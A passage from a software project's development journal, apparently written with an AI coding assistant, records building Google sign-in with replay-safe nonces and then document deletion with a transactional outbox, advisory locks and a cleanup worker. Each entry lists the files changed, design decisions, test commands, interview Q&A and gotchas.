  more code that can go wrong.
- *A wrong secret does not use the nonce up.* Rejected: delete on every attempt. Then
  anybody who sees a nonce could spoil the login of the real user. A nonce is less
  private than the secret: the page hands it to Google. Guessing a secret of 256 bits is not possible.
- *Claims first, nonce second.* Rejected: the nonce first. Then a token that Google never
  signed could use up the nonce of somebody else.
- *The keys come only from `https://www.googleapis.com/oauth2/v3/certs`*, compared as a
  whole text at startup. Rejected: "any https address" (G1). Whoever chooses where the
  keys come from can sign a token for any account. The address is Google's `jwks_uri`.
- *A rule of its own for starts.* Rejected: the counter of the login. A page starts a login
  when it opens, so opening the login page five times would lock the password login.
- *New accounts count as registrations.* Rejected: no count. Google sign-in would be a way
  around the limit of 3 new accounts an hour.
- *After a refused INSERT, look again for the Google account.* Rejected: answer 409. The
  same person in two tabs would get an error although their account was just made. And
  PostgreSQL may name the email rule or the Google rule first, so both errors are handled.
- *The stored email is not updated* when the email at Google changes. It could belong to
  another account here, and "nothing is changed" is the simpler promise.

**Commands:**
```bash
cd backend
uv run ruff check . && uv run ruff format --check . && uv run mypy
uv run pytest --cov                                   # 1,970 passed, 2 skipped, 83.39%
uv run pytest tests/test_google_nonce.py tests/test_google_auth_service.py \
  tests/test_google_auth_routes.py                    # 116 tests, no Docker
uv run pytest -m integration tests/integration/test_google_auth.py \
  tests/integration/test_google_nonce.py tests/integration/test_auth.py \
  tests/integration/test_rate_limit.py tests/integration/test_migrations.py \
  tests/integration/test_models.py tests/integration/test_admin.py   # 100 passed
```
The full suite (`make test-all`) was not run for this step. No real Google token has been
checked yet: that needs a client ID (G4). The `api` container was not rebuilt.

**Interview Q&A:**
1. *How do you stop a stolen Google ID token from being replayed?* The token must contain a
   nonce that my server gave out. The nonce is stored in Redis for ten minutes and deleted
   when it is used. The request must also bring a secret that only the starting browser
   has. Check and delete are one Lua script, so of many copies exactly one passes.
2. *Two requests register the same Google account at the same moment. What happens?* Both
   find no user and both insert. The unique constraint on `google_sub` (or on the email)
   refuses the second. That request rolls back, reads the user that the first one saved,
   and logs in. One row, and nobody sees an error.
3. *A user has a password account. Somebody signs in with Google using the same email. Why
   do you not connect them?* A matching email does not prove it is the same person. If I
   connected them, the Google account would get all documents of the password account. I
   answer 409 and change nothing. Connecting needs the user to prove both, which is a
   separate feature.

**Gotchas:**
- **`int(1.5)` is 1.** The store turned the answer of Redis into a number, so a strange
  answer could have meant "the nonce was right". It now accepts only the three exact
  integers of the script. Found by a test with odd answers.
- **The fake database refused every second password account.** It compared
  `google_sub == google_sub`, and `None == None` is true in Python. In PostgreSQL two NULLs
  are never equal. The fake now only compares real values.
- **All new tests passed on the first run**, which proves little. So I broke the code on
  purpose in five ways (nonce before the token, a wrong secret deletes, connect by email,
  no registration count, no recovery after the race). Each was caught. The Lua script can
  only be caught by the tests with the real Redis: the fake does not run Lua.
- **A concurrent duplicate can be reported as an email error.** The same Google account
  has the same email, and PostgreSQL names whichever rule it checks first. Treating only
  `uq_users_google_sub` as "the same person was faster" would have answered 409.
- **The nonce expires while a page stays open.** After ten minutes the page must ask for a
  new one before the click can work. That is a task for the frontend in G3.

## 2026-12-20 — Before Phase 10: Google sign-in, step G3 (the button on the pages)

**Built:** The login and the registration page now show the official "Continue with
Google" button below their own button, with an "or" line between them. It appears only if
the server says that Google sign-in is on. A click opens Google's window. The answer of
Google goes to our server together with the secret, and the server gives the same access
and refresh tokens as a password login. Password login and registration are unchanged.

**Files:**
- `frontend/src/features/auth/google/gis.ts` (new) — loads the script of Google once, and
  the types of the two functions we use
- `frontend/src/features/auth/google/sign-in.ts` (new) — the login itself: nonce, secret,
  setup of Google, the answer of Google, errors, refresh
- `frontend/src/features/auth/google/GoogleSignIn.tsx` (new) — the "or" line, the place of
  the button, the messages
- `frontend/src/features/auth/google/google.test.tsx` (new) — 45 tests
- `frontend/src/api/auth.ts` — `getAuthProviders`, `startGoogleLogin`, `logInWithGoogle`
- `frontend/src/features/auth/AuthForm.tsx` — a new optional place `alternative`
- `frontend/src/features/auth/LoginPage.tsx`, `RegisterPage.tsx` — put `<GoogleSignIn />` there
- `frontend/src/test/fakeApi.ts`, `app.tsx`, `setup.ts` — test helpers (see below)
- No new npm package. `package.json` and `package-lock.json` are unchanged.

**How it works:**
1. The page asks `GET /auth/providers` once. `{"google": null}` or no answer: nothing of
   Google is shown, no script is loaded, and no nonce is asked for.
2. With a client ID, `sign-in.ts` adds `<script src="https://accounts.google.com/gsi/client">`
   to the page and asks our server `POST /auth/google/nonce`. The script comes first: if a
   blocker stops it, the server is not asked at all.
3. It calls `google.accounts.id.initialize({client_id, nonce, callback, auto_select: false,
   ux_mode: 'popup'})`, once for this nonce. Then the component asks Google to draw its
   button with `renderButton`.
4. The user clicks and chooses an account in Google's window. Google calls our callback
   with an ID token. The nonce is inside that token, signed by Google.
5. The callback reads the nonce from the token, finds the secret that belongs to it in
   memory, removes it from memory, and sends `POST /auth/google {credential, secret}`.
6. The answer is a token pair. `startSession(tokens)` stores it, exactly like a password
   login. `GuestRoute` sees the session and opens the app, or the page that was asked for.
7. After nine of the ten minutes of a nonce, a new one is fetched and Google is set up
   again, but only while the tab is visible and a button is on the page.

Why `sign-in.ts` lives outside of React: React StrictMode shows a component, removes it
and shows it again. Moving from login to registration does the same. If the nonce were
fetched in a component, each of these would fetch a new one and set Google up again.
So the state is in plain variables of the module (one per tab), and a component only says
"a button is on the page now" (`attachGoogleSignIn`) and reads the state with
`useSyncExternalStore`, the same way `AuthProvider` reads the session.

What the user sees when something goes wrong:
- 409 `account_exists`: "An account with this email already exists. Log in with your email
  and password." The form stays filled. A new nonce is fetched for the next try.
- 401 `google_nonce_invalid` or `google_token_invalid`, 403 `google_email_not_verified`:
  the message of the server, and a new nonce (the server has used the old one up or will
  not take it).
- 429 and 503 at the login: the message of the server ("Too many requests. Please try
  again in N seconds."). The nonce is kept, because the server did not look at it.
- 429 and 503 at the start, or the script of Google does not load: the message, no button
  of Google, and a button "Try Google sign-in again". The page never repeats by itself.
- 404: "Google sign-in is not available right now." (it was switched off meanwhile).

**Key concepts:**
- **Google Identity Services (GIS):** the script of Google for sign-in in a browser. It
  draws the button inside its own frame, so our page cannot fake a click or read the
  Google password. It hands our page only an ID token.
- **Official button:** `renderButton` draws it. Google does not allow a self-made button
  with its logo for this flow, and its own button keeps Google's rules for colours and text.
- **One Tap and automatic sign-in:** One Tap is a small window of Google that appears
  without a click. It only appears if code calls `google.accounts.id.prompt()`. We never
  call it, and our type for the script does not even have it. `auto_select: false` means
  that nobody is logged in without a click.
- **Module state and `useSyncExternalStore`:** state that must live longer than a component
  goes into a module. `useSyncExternalStore(subscribe, getSnapshot)` lets React read it and
  draw again when it changes. The snapshot must be the same object until something changes.
- **React StrictMode:** in development, React runs every effect, its cleanup, and the effect
  again. This finds effects that are not safe to repeat. Production runs them once.
- **In-flight promise:** `preparing` holds the promise of the request that is on its way.
  A second caller sees it and does nothing. This is how two callers share one request.
- **Epoch counter:** a number that grows when everything starts again (after a login). An
  answer that arrives late compares its number with the current one and is dropped.
- **Page Visibility API:** `document.visibilityState` and the `visibilitychange` event say
  if the tab is in front. A tab in the background gets no new nonce.
- **In-memory secret:** the secret is in a variable of `sign-in.ts` only. Not in
  sessionStorage, localStorage, a cookie, the address, the page or React state. A reload
  loses it, and the page asks for a new one. Script from another tab or site cannot read it.
- **ResizeObserver:** tells us the width of the form. Google needs the width of its button
  in pixels (at most 400), so a narrow phone gets a narrower button.

**Decisions:**
- State in a module, and not in a React hook or a context. Rejected: `useEffect` with
  `useRef` guards in the component. A ref lives only as long as its component, so going
  from login to registration would fetch a second nonce and call `initialize` again.
- The secret is looked up by the nonce inside the token. Rejected: "always send the newest
  secret". After a refresh, a window of Google that was opened before can still answer
  with the old nonce. With the newest secret, the server would refuse that login.
- A new nonce one minute before the old one ends, plus a fallback: if the server still says
  401, show the message and fetch a new one. Rejected: fetch a nonce at the click. The
  click happens inside Google's frame, so our page does not see it in time.
- The question about providers is not retried and does not block the form. Rejected:
  waiting for it before showing the page. Password login must work if this request fails.
- The button is below the form's own button. Rejected: above the form. That would move
  every existing field down and change the first look of both pages.
- Tests: `fakeApi` answers `/auth/providers` with `{"google": null}` by itself unless a
  test asks for it. Rejected: adding the request to the lists in 20 older tests. They are
  not about Google, and a default server has it switched off.
- `getAuthProviders` does not take the abort signal of the query. With the signal, StrictMode
  cancels the first request and sends a second one.

**Commands:**
```bash
cd frontend
npm run lint
npm test                                  # 270 tests
npx vitest run src/features/auth/google   # only the 45 Google tests
npm run build
```

**Interview Q&A:**
1. *How do you stop React StrictMode from fetching two nonces?* The fetch is not in the
   component. A module keeps the promise of the request that is on its way and the nonce it
   got. The component only reports that it is on the page. A second report finds the
   promise or a fresh nonce and does nothing.
2. *Where is the browser secret, and why not in sessionStorage?* In a variable of one
   module. Storage can be read by any script that runs on the page, and it stays after the
   tab should have forgotten it. The secret is needed for one request, so memory is enough.
   The price is small: a reload asks for a new nonce.
3. *What happens if the user leaves the login page open for an hour?* A nonce lives ten
   minutes. A timer fetches a new one after nine, but only in a visible tab. A tab that
   was hidden gets its new nonce when the user comes back. If a click still arrives with an
   old nonce, the server answers 401, the page says "expired, try again" and is ready.

**Gotchas:**
- **Two requests for providers in StrictMode.** TanStack Query cancels a request when its
  component is removed, if the request uses the query's signal. StrictMode removes the
  component at once, so the request was sent twice. Fix: no signal for this one request.
- **A script that never answers.** A `<script>` tag has no timeout. Ours gives up after ten
  seconds, removes the tag (a failed tag never loads again) and lets the user try again.
- **Mutation check.** Ten deliberate mistakes in the code. The first run missed two: a
  used secret that could be sent again, and a failed start that repeats when the tab is
  shown again. Two tests were added. Now all ten are caught.
- **Google's button is at most 400 px wide.** The registration form is 420 px wide, so the
  button there is 10 px shorter on each side than "Create account". It is centred.
- **The registration page is 88 px higher now.** In a window of 1536 x 730 it already
  scrolled by 64 px. Now it scrolls by 152 px, and the Google button sits at the lower
  edge of the window. The login page still fits without scrolling.
- **Not checked yet:** the real script of Google and a real Google account. The tests and
  the layout check use a stand-in with the size of the real button. That is step G4, with
  a real client ID. Page headers (CSP, `Cross-Origin-Opener-Policy:
  same-origin-allow-popups`) for Google are a task for Phase 10.

## 2026-12-20 — Before Phase 10: Google sign-in, step G4 (containers, live check, guide)

**Built:** The `api` and the `frontend` container were built again, one after the other, so
that they run the Google code of G1 to G3. The rebuilt pair was checked live: the three
routes, the logs, and the real page in Chrome. A guide for Google sign-in was written:
how to switch it on, how a login works, the account rules, and the manual test.
**The test with a real Google account is not recorded here yet:** at the time of this
entry `.env` had no client ID, so the API answered `{"google": null}`.

**Files:**
- `docs/google-sign-in.md` (new) — setup, flow, account rules, limits, messages, manual
  test, what to do if the button does not appear, what is left for Phase 10
- `docs/README.md` — a link to the guide
- `.env.example` — the comment pointed to a `README.md` that does not exist yet. It now
  points to `docs/google-sign-in.md`.
- No code was changed in this step.

**How it works:**
1. `docker compose build api`, then `docker compose up --detach --wait --no-deps api`.
   The same two commands for `frontend`. `--wait` returns when the health check passes.
   `--no-deps` leaves Postgres, Redis and the worker alone.
2. All six containers were healthy afterwards. `GET /auth/providers` answered
   `{"google": null}`, and `POST /auth/google/nonce` answered 404: switched off.
3. Smoke test: the API was started once with a placeholder client ID, given on the command
   line (`GOOGLE_AUTH_ENABLED=true GOOGLE_CLIENT_ID=smoke-test... docker compose up ...`).
   - `GET /auth/providers` showed the ID, also through the proxy of the page.
   - `POST /auth/google/nonce`: 200, a nonce and a secret of 43 characters each,
     `expires_in` 600, `Cache-Control: no-store`.
   - `POST /auth/google` with a text that is no token: 401 `google_token_invalid`. With an
     extra field: 422.
   - The API logs of these requests held the path and the status only. The nonce, the
     secret and the credential appeared 0 times.
4. The real page in Chrome (Vite dev server in the container, so React StrictMode is on),
   with the real API. Only the script of Google was a stand-in, so nothing went to Google.
   One request for providers, one nonce request, one `initialize`, no `prompt()`. Still one
   of each after login -> register -> login. A token with our nonce but without a real
   signature was refused by the server, the page showed "The sign-in with Google did not
   work. Try again.", fetched one new nonce and stayed on `/login`. Storage stayed empty.
5. The API was started again without the placeholder. It is switched off again, as `.env`
   says. Users before and after: 1 admin, 4 users, 0 with a Google account.

**Key concepts:**
- **Build and start are two things.** `build` makes a new image from the code. `up` makes a
  container from the image and gives it the environment. New code needs both. A new value
  in `.env` needs only `up`: Compose sees the changed value and makes a new container.
- **`${NAME:-default}` in `docker-compose.yml`:** Compose fills it in when `up` runs. It
  looks at the shell first, then at `.env`, then takes the default. That is why a value on
  the command line could switch Google on for one start without touching `.env`.
- **Health check:** a command that Docker runs inside the container every few seconds.
  "healthy" means that the last runs succeeded, not only that the process exists.
- **Authorized JavaScript origin:** the address of a page (scheme, host, port) that may use
  a client ID. Google compares it exactly. `http://localhost:5173` and
  `http://127.0.0.1:5173` are two different origins.
- **Smoke test:** a short check that the main path works at all, right after a deployment.
  It does not replace the tests. It finds what tests cannot: a wrong image or setting.
- **`sessionStorage`:** storage of one tab. A reload keeps it, a closed tab loses it. Our
  refresh token lives there, so F5 keeps the login, and a new tab starts logged out. This
  is the same for a password login and a Google login.

**Decisions:**
- The guide is `docs/google-sign-in.md`, next to `docs/data-lifecycle.md`. Rejected: a new
  `README.md` in the root now. The README is Phase 11.1 and needs numbers from
  `evals/results/`. A half README would have to be rewritten.
- A placeholder client ID for the smoke test, given on the command line. Rejected: editing
  `.env`. That file is never read or changed by the assistant. Also rejected: skipping the
  live check until the real ID is there. Then a problem of the image and a problem of the
  Google setup could not be told apart.
- The script of Google was a stand-in in the browser check. Rejected: loading the real one
  with the placeholder ID. Google would only answer with an error for an unknown client.
- The `worker` was not rebuilt. It was not asked for, and it does not serve logins.

**Commands:**
```bash
docker compose build api      && docker compose up --detach --wait --no-deps api
docker compose build frontend && docker compose up --detach --wait --no-deps frontend
docker compose ps
curl http://localhost:8000/api/v1/auth/providers
# after the two Google lines are in .env:
docker compose up --detach --wait api
```
The manual test is in `docs/google-sign-in.md`, section "Check it by hand".

**Interview Q&A:**
1. *You changed a value in `.env`, but the container still has the old one. Why?* The
   environment is given to a container when it is created. `docker compose up` compares
   the settings and creates a new container if they changed. `restart` keeps the old one.
2. *Why must the page be opened as `localhost` and not `127.0.0.1`?* Google ties a client
   ID to a list of origins and compares the text exactly. An origin is scheme, host and
   port. `127.0.0.1` is another host name, so the button would not load.
3. *How do you check that no token ends up in the logs?* Make a login, keep the nonce, the
   secret and the credential in the test script, then search the logs of the container
   for these exact texts. Here each was found 0 times. Only path and status are logged.

**Gotchas:**
- **Google stayed switched off after the rebuild.** The container had
  `GOOGLE_AUTH_ENABLED=false` and no client ID. The setup in the Google Cloud Console does
  not reach the API by itself: the two lines must be in `.env`, and the API needs `up`.
- **The worker was "unhealthy" for two minutes.** During the build the machine was busy
  (1.4 GB of free memory), and four health checks ran longer than their 10 seconds. The
  worker itself kept working, and the state went back to healthy without any action.
- **`.env.example` named a file that does not exist.** It said "described in README.md".
- **Not checked yet:** a login with a real Google account, with the real script of Google.
  The worker still runs the image from before G2.

## 2026-12-20 — Phase 10.0a: Clean-up after deleted documents (table, lock, worker job)

**Built:** The part of "delete a document" that runs after the row is gone. A new table
remembers which vectors and files still have to be removed. A worker job removes them, checks
that they are gone, and looks a second time a minute later. A lock tells the clean-up that
no worker is still processing that document. Nobody can delete a document yet: the route
comes in 10.0b. The migration is applied to the development database (backup taken first;
all old tables have the same row counts and checksums as before).

**Files:**
- `backend/migrations/versions/20261220_1800_create_document_deletions.py` (new) — the table
- `backend/src/app/models/document.py` — `DocumentDeletion`, `DeletionStatus`
- `backend/src/app/repositories/document_deletion.py` (new) — `add`, `take`, `list_due`,
  `confirm_later`, `postpone`, `give_back`, `give_up_exhausted`, `remove`
- `backend/src/app/repositories/document.py` — `exists`
- `backend/src/app/services/document_lock.py` (new) — `DocumentLocks`, `HeldLock`, `lock_key`
- `backend/src/app/services/document_cleanup.py` (new) — `DocumentCleanupService`
- `backend/src/app/services/ingestion.py` — holds the lock, and asks before every write
- `backend/src/app/services/job_queue.py` — `clean()`, `CLEAN_JOB`
- `backend/src/app/vectorstore/chroma.py` — `delete_document`, `count_document`
- `backend/src/app/worker.py` — job `clean_deleted_document`, cron `queue_cleanups`
- `docs/data-lifecycle.md` — the new rules, "removed from the app" against "physically removed"
- Tests: `tests/integration/test_document_cleanup.py` (new), `tests/integration/test_document_lock.py`
  (new), and additions in `test_migrations.py`, `test_worker.py`, `test_job_queue.py`,
  `test_models_metadata.py`, `ingestion_world.py`, `integration/conftest.py`

**How it works:**
1. When a document is deleted (10.0b), one transaction deletes its row and writes a row
   into `document_deletions`: owner, document ID, storage key. From that moment the app
   cannot reach the document. The vectors and the files are still there.
2. A worker job makes an *attempt*. First it takes the row with one `UPDATE ... WHERE it is
   due ... RETURNING`. That counts the attempt and moves `next_attempt_at` three minutes
   into the future, so no second worker starts on it.
3. It takes the lock of the document. If a worker is still processing that document, the
   lock is taken, and the attempt ends with `document_busy`. It is tried again later.
4. First visit (`pending`): delete the vectors (filter: `owner_id` and `doc_id`), the file
   and the thumbnail. Check that all three are gone. The row becomes `confirming`.
5. Second visit, a minute later (`confirming`): look again. If something is there, remove
   it and come back. If nothing is there, delete the row, still under the lock. Done.
6. A problem (ChromaDB down, disk error, too slow) is saved as a short code. The next
   attempt waits 1, 2, 4, 8, 16, 32, then 60 minutes. After 10 attempts the row becomes
   `failed`, stays, and an error is logged. A person has to look.
7. Every minute a cron job queues all rows that are due. So a lost job, a crashed worker
   or a restart only costs time.

Two moments, not one: the document is *removed from the app* at once (step 1). It is
*physically removed* later (steps 4 and 5), normally within seconds, but minutes or more
if the worker is busy or ChromaDB is down. In between nothing in the app can reach the
vectors or the file, because search and downloads start from the row in PostgreSQL.

Why a running ingestion cannot write after the clean-up:
- It takes the lock *before* it reads the row, and keeps it to the end. So the clean-up
  and an ingestion of the same document never run at the same time.
- An ingestion that starts after the deletion finds no row and does nothing.
- Right before each write (thumbnail, vectors) it asks: does the row still exist, and do
  I still have the lock? If not, it stops. A connection that broke loses the lock without
  telling anybody, so it must ask PostgreSQL (`pg_locks`).
- The second visit comes later than any single write to ChromaDB can take (30 seconds).

Known limits: a worker that is killed in the middle of copying a file can leave a part
file with a random name, which no clean-up knows. Vectors are only looked for in the
collection of the current embedding model. A `failed` row is only visible in the log and
in the table for now (`docs/data-lifecycle.md` has the two SQL statements).

**Key concepts:**
- **Transactional outbox:** when a change in the database must cause work somewhere else,
  write a row about that work in the same transaction. Either both exist or neither. A
  worker reads the rows and does the work. Nothing is lost if the queue or a server fails.
- **Advisory lock:** a lock in PostgreSQL on a number that the programs agree on, not on a
  row. `pg_try_advisory_lock` never waits. It belongs to one connection, and PostgreSQL
  frees it when that connection ends, so a crashed worker cannot keep it.
- **Lease:** "this is mine until 12:03". If the holder crashes, nobody has to free
  anything: after that time, others may take it. Here it is `next_attempt_at`.
- **Idempotent:** doing a step twice has the same result as doing it once. "Delete if it
  is there" is idempotent. That makes "try again" always safe.
- **Exponential backoff:** wait twice as long after each failure, up to a limit. A service
  that is down is not asked 60 times a minute.
- **At-least-once:** a job can run more than once (crash after the work, before it is
  recorded), but never zero times. It is only safe together with idempotent steps.
- **Fencing by a check before the write:** a worker that was told to stop may not know it.
  So it must ask the source of truth right before it changes something.

**Decisions:**
- *The lock is the proof that no ingestion runs.* Rejected: wait until `claimed_until`
  has passed. That is a guess from a clock: it says when a worker should have stopped, not
  that it has.
- *Two visits before the row is removed.* Rejected: remove it after the first check. A
  request that ChromaDB has already received, or a file copy in a thread, can still land
  a moment after the processing itself has ended.
- *The write check asks for the row, not for the claim.* Rejected: stop if the claim is
  lost. If another worker takes over a document that still exists, vectors that are paid
  should still be saved, so that the next attempt does not buy them again.
- *The database refuses a storage key that does not hold the document ID* (check
  constraint). Rejected: trust the code. A wrong key would delete another user's file.
- *No foreign keys in `document_deletions`.* Rejected: `ON DELETE CASCADE` to `users`.
  Deleting a user would then delete the only record of files that still exist.
- *`failed` after 10 attempts, and no automatic retry after that.* Rejected: retry for
  ever. A problem that nobody looks at would never be seen.
- *The attempt is counted when it starts.* Rejected: count when it fails. A row that
  crashes every worker would never be counted.

**Commands:**
```bash
cd backend
uv run pytest tests/test_worker.py tests/test_job_queue.py tests/test_models_metadata.py
uv run pytest -m integration tests/integration/test_document_cleanup.py \
    tests/integration/test_document_lock.py tests/integration/test_migrations.py
uv run alembic upgrade head        # adds the table (back up the database first)
```
Mutation check: 20 single lines of the new code were broken, one at a time (no lock, no
check before a write, no owner filter, no limit of attempts...). A test failed each time.
Rows that have failed, and how to start them again: `docs/data-lifecycle.md`.

**Interview Q&A:**
1. *A document is deleted while a worker processes it. How do you make sure that nothing
   is left behind?* The delete removes the row and records the clean-up in one
   transaction. The worker holds a lock for its whole run and asks for the row before each
   write, so it stops. The clean-up needs the same lock, so it cannot run next to the
   worker. Then it deletes, and a minute later it checks again before it forgets the job.
2. *Why not delete the vectors and the file inside the request?* Three systems cannot be
   changed in one transaction. If ChromaDB is down, the request would fail, or the row
   would be gone and the rest forgotten. With a row that records the work, the request is
   fast and the work is repeated until it is done.
3. *Could an old clean-up delete a file that the user has uploaded again?* No. The
   clean-up only knows the ID of the deleted document. The new upload has a new ID, so
   another storage key and other vectors. The database also refuses a clean-up row whose
   key does not contain its own document ID.

**Gotchas:**
- **A pooled connection keeps its session lock.** An advisory lock belongs to the
  connection, and a pool gives that connection to the next caller. So the lock is released
  before the connection goes back, and if that fails, the connection is closed for good.
- **`pg_locks` shows all databases of the server.** A test that ended the holder of "any
  advisory lock" would also have hit the worker of the development stack. The tests filter
  by the current database.
- **Paid vectors would have been thrown away.** My first write check asked for the claim.
  A takeover by another worker then lost a batch that was already paid. The check now asks
  only if the document exists (and for the lock).
- **`int ** int` is `Any` for mypy** (the result could be a float for a negative
  exponent). `1 << (n - 1)` has a clear type.
- **A lock that is asked for only before a purchase is asked too early.** The mutation
  check showed that no test noticed when the write check ignored the lock. A test now
  ends the connection of the lock while OpenAI is answering: nothing may be written then.
- **The test machine was slow** (about 1 GB of free memory): 4 to 8 seconds per
  integration test. A first run seemed to hang, but it was only slow.

## 2026-12-20 — Phase 10.0b: Delete a document (route, safe clean-up, admin view)

**Built:** A user can delete an own document with `DELETE /api/v1/documents/{id}`. The row
goes in the request, and the worker from 10.0a removes the file and the vectors. The
clean-up was made stricter: it never forgets a deleted document, it undoes late writes, it
finds files of uploads that died, and it looks in the collections of all embedding models.
Admins can see what is waiting and what has failed.

**Files:**
- `backend/migrations/versions/20261220_2100_keep_cleaned_document_deletions.py` (new):
  status `verified` and the column `checks`.
- `backend/src/app/models/document.py`: `DeletionStatus.VERIFIED`, `DocumentDeletion.checks`.
- `backend/src/app/repositories/document_deletion.py`: `announce`, `take_back`,
  `found_empty`. `remove` is gone.
- `backend/src/app/repositories/document.py`: `delete`, `is_ready_index`, `list_existing`.
- `backend/src/app/repositories/admin.py`, `schemas/admin.py`, `services/admin.py`,
  `api/v1/admin.py`: `GET /admin/cleanups`.
- `backend/src/app/services/documents.py`: `delete`, the upload announcement, a safer
  repair upload.
- `backend/src/app/services/document_cleanup.py`: looks that never end, the check that the
  document has no row.
- `backend/src/app/services/ingestion.py`: `_write` asks before and after each write.
- `backend/src/app/services/media_texts.py`, `services/agent/document_tools.py`: a summary
  is only written and shown for a document that is still there.
- `backend/src/app/services/chat_history.py`, `schemas/chat.py`: `deleted_documents`.
- `backend/src/app/storage/base.py`, `storage/local.py`: part files, `anything_left`.
- `backend/src/app/vectorstore/chroma.py`, `worker.py`: the family of collections.
- `backend/src/app/api/v1/documents.py`, `api/rate_limits.py`, `core/config.py`,
  `.env.example`: the route and its limit `document_delete`.
- Tests: `tests/integration/test_document_delete.py` (new), `test_document_cleanup.py`,
  `test_migrations.py`, `test_admin.py`, `test_chat_history.py`, `test_documents.py`,
  `tests/test_upload_routes.py`, `test_rate_limit_routes.py`, `test_admin_routes.py`,
  `test_agent_document_tools.py`, `test_storage.py`, `agent_fakes.py`.
- `docs/data-lifecycle.md`: rewritten for the finished design.

**How it works:**
1. The route checks the login, then the rate limit (30 per minute per user).
2. `DocumentService.delete` opens one transaction. It locks the row of this owner and
   this ID. No row: 404, the same for "not yours" and "does not exist". Then it writes
   the `document_deletions` row and deletes the `documents` row. PostgreSQL deletes
   `chunks` and `media_texts` with it.
3. After the commit it tells the queue. If Redis is down then, nothing is lost: the worker
   looks into the table every minute.
4. The worker removes vectors, file and thumbnail, and checks. Later it looks again:
   after 1 minute, 5 minutes, 1 hour, 1 day, then every week. The row stays for ever with
   the status `verified`. If a look finds something, it removes it and starts again.
5. A worker that is processing the document asks "does the row still exist?" before and
   after every write. After a "no" it removes its own write and stops.
6. An upload writes a `document_deletions` row before it saves the file, due in 15
   minutes, and removes it in the transaction that saves the document. If the upload dies,
   the worker removes the file.
7. Old answers keep their text and sources. The history answer adds `deleted_documents`:
   the cited IDs that the user no longer has. It is computed when the chat is read, with
   one query per page. Nothing saved is changed.

**Key concepts:**
- **Transactional outbox:** the work for another system (delete vectors, delete a file)
  is written into a table in the same transaction as the change itself. Either both are
  saved or none. A worker reads the table later. A message in Redis alone could be lost.
- **Tombstone:** a small row that says "this was deleted". We keep it for ever, so the
  clean-up can come back and check. Without it, nobody would know what to look for.
- **Reconciliation:** comparing what should be there with what is there, again and again,
  and repairing the difference. It replaces "wait 60 seconds and hope".
- **Check after write, with undo (compensation):** a check before a write can be out of
  date when the write happens. So the writer also checks afterwards, and removes its own
  write if the document is gone.
- **Write-ahead intent:** say what you are going to create before you create it. If you
  die in the middle, the note is still there, and somebody else can tidy up.
- **Row lock (`SELECT ... FOR UPDATE`):** the second transaction that wants the same row
  waits until the first is over. Ten deletions at once: one deletes, nine find no row.
- **Fail closed:** if Redis cannot count the request, the route answers 503 and deletes
  nothing. A change must never run uncounted.
- **Same 404 for "not yours" and "not there":** otherwise the answer would tell an
  attacker which document IDs exist.

**Decisions:**
- *Keep the row and look again for ever* instead of removing it after one more look a
  minute later (10.0a). Rejected because no waiting time proves that nothing arrives late:
  a request that ChromaDB has received can finish after its sender is gone.
- *Look only for deleted IDs* instead of a job that removes every file and vector without
  a row. Rejected because that job is destructive: one wrong setting (two databases on one
  ChromaDB, as the tests and the dev stack share one server) and it deletes living data.
- *Announce the file of an upload in the same table* instead of a separate sweep of the
  upload folder. Rejected because a sweep needs "old enough" guesses and its own code for
  each storage.
- *`deleted_documents` computed at read time* instead of changing the saved sources.
  Rejected because history must stay as it was written, and a write to every old message
  inside the delete request would make that request slow.
- *Check the document before and after a summary* instead of trusting the tool's first
  look. Rejected because the model needs seconds, and the document can go in that time.

**Commands:**
```bash
cd backend
uv run ruff check . && uv run ruff format --check . && uv run mypy
uv run pytest                                   # 1987 passed, 2 skipped
uv run pytest -m integration tests/integration/test_document_delete.py   # 23 passed
uv run pytest -m integration tests/integration/test_document_cleanup.py tests/integration/test_migrations.py
uv run alembic upgrade head                     # after a backup
# With a token in $TOKEN and an ID in $ID:
curl -i -X DELETE -H "Authorization: Bearer $TOKEN" http://localhost:8000/api/v1/documents/$ID   # 204
curl -i -X DELETE -H "Authorization: Bearer $TOKEN" http://localhost:8000/api/v1/documents/$ID   # 404
```

**Interview Q&A:**
1. *The row is deleted, then the server crashes before the file is removed. What now?*
   Nothing is lost. The `document_deletions` row was saved in the same transaction as the
   deletion. A worker reads the table every minute and removes the file. The job in Redis
   is only a faster way to start.
2. *How do you know that no worker writes vectors after the clean-up?* I do not rely on
   knowing it. The lock keeps a living worker and the clean-up apart. The worker asks
   before and after each write and undoes a late one. And if all of that fails, the
   clean-up comes back every week and removes what it finds. Only the last part is a
   guarantee, and it is safe because it can only name deleted IDs.
3. *Why can an old cached answer not be shown after a deletion?* The key of a cached
   answer contains the IDs of the ready documents of the user. After a deletion that list
   is different, so the old key is never asked for again. Nothing has to be removed from
   Redis for this to be correct.

**Gotchas:**
- **`op.f()` in a migration.** The naming convention turned `ck_document_deletions_status`
  into `ck_document_deletions_ck_document_deletions_status`. `op.f(name)` says "this name
  is final".
- **Taking the announcement back after a stopped clean-up.** `give_back` sets `attempts`
  back to 0, so "attempts = 0" alone did not prove that no worker had started. The rule
  now also needs `next_attempt_at` to be in the future.
- **A cancelled upload must keep its announcement.** The thread that copies the file
  cannot be stopped. If the announcement were removed, the file could arrive afterwards
  and stay.
- **Three old upload tests broke.** They break "the commit" to test failures. An upload
  now has an earlier commit (the announcement), so the helper lets the first one pass.
- **A test fixture must not reach the dev stack.** My first history test uploaded through
  the real service, which would have written into the real upload folder and queue. It
  now inserts rows.
- **mypy cannot type a lambda with default arguments** (`lambda batch=batch: ...`). A
  small named function has a clear type.

## 2026-12-20 — Phase 10.0c: Delete button, confirmation, deleted sources (frontend)

**Built:** Every row on the Documents page has a delete button. It opens a dialog that
names the file and asks. After a yes the row disappears, the sidebar counts one less, and
old answers show "This document was deleted." on that source. The admin page has a new
part about the clean-up.

**Files:**
- `frontend/src/api/client.ts`: the method `DELETE`.
- `frontend/src/api/documents.ts`: `deleteDocument`, `isDocumentGone`.
- `frontend/src/api/admin.ts`, `api/types.ts`: `getAdminCleanups`, `AdminCleanups`,
  `SavedMessage.deleted_documents`.
- `frontend/src/lib/queryClient.ts`: `DELETED_DOCUMENTS_KEY`.
- `frontend/src/features/documents/DeleteDocumentDialog.tsx` (new).
- `frontend/src/features/documents/DocumentList.tsx`, `DocumentsPage.tsx`: the button, the
  announcement, the empty state.
- `frontend/src/features/documents/useDocuments.ts`: `useDeleteDocument`,
  `withoutDocument`, `useDeletedDocuments`.
- `frontend/src/features/documents/Thumbnail.tsx`, `VideoPlayer.tsx`: the note after a 404.
